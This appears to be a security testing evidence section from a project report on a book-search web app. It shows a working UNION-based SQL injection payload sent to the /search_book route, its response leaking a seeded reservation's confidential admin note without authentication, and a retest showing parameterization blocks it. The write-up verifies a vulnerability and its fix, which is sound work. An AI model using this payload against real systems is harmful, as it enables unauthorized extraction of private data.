# V2 — Search SQL Injection: Dynamic Testing Evidence

Test data: one book (`Clean Code`, id=1) and one reservation (id=1, `user_id=2` [alice], `status="pending"`, `admin_notes="secret admin note about alice"`) were seeded for this test.

## Vulnerable application — UNION-based extraction succeeds

**Baseline (normal search):**
```
GET /search_book/Clean
→ {"success":true,"data":[{"id":1,"title":"Clean Code","author":"Robert Martin",...}]}
```

**UNION payload (unauthenticated, no cookie sent):**
```
GET /search_book/A' AND 1=0 UNION SELECT NULL AS A, NULL AS c, NULL AS f, * FROM reservations --
→ HTTP/1.1 200 OK
{"success":true,"data":[{
  "id":null,"title":null,"author":null,
  "description":1,"isbn":2,"quantity":1,
  "available_quantity":"pending",
  "image_url":"2026-11-20 21:06:14",
  "created_at":"2026-11-20 21:06:14",
  "updated_at":"secret admin note about alice"
}], "query":"..."}
```

Column-count matching between the `books` table (10 columns) and the UNION (3×NULL + 7 `reservations` columns = 10) causes the JSON keys to be mislabeled, but the values are unambiguous: `user_id=1` (mislabeled as `description`), `book_id=2` (mislabeled as `isbn`), `status="pending"` (mislabeled as `available_quantity`), and the reservation's confidential `admin_notes` text appears verbatim in the last field. No authentication was used for this request.

## Modified application — retest

```
GET /search_book%27 AND 1=0 UNION SELECT NULL AS A, NULL AS c, NULL AS f, * FROM reservations --
→ HTTP/1.1 200 OK   {"success":true,"data":[]}

(control) GET /search_book%27Clean
→ HTTP/1.1 200 OK   {"success":true,"data":[{"id":1,"title":"Clean Code",...}]}
```

The UNION payload now returns an empty result set (treated as a literal, non-matching search string); normal search still functions correctly.

**Conclusion:** unauthorized cross-table data extraction confirmed in the vulnerable version; parameterization confirmed to block the identical payload in the modified version. This matches the project's own retest screenshots (Figures 14–15 in the main report).

## Route-pattern note

Vulnerable frontend (`views/books.html`): `fetch(\`/search_book/${query}\`)` → matches backend `/search_book/:query` (with slash).
Modified frontend (`views/books.html`): `fetch(\`/search_book${query}\`)` → matches backend `/search_book:query` (no slash).

Both are internally consistent; the no-slash route style is unconventional but functions correctly end-to-end, confirmed by the retest above.
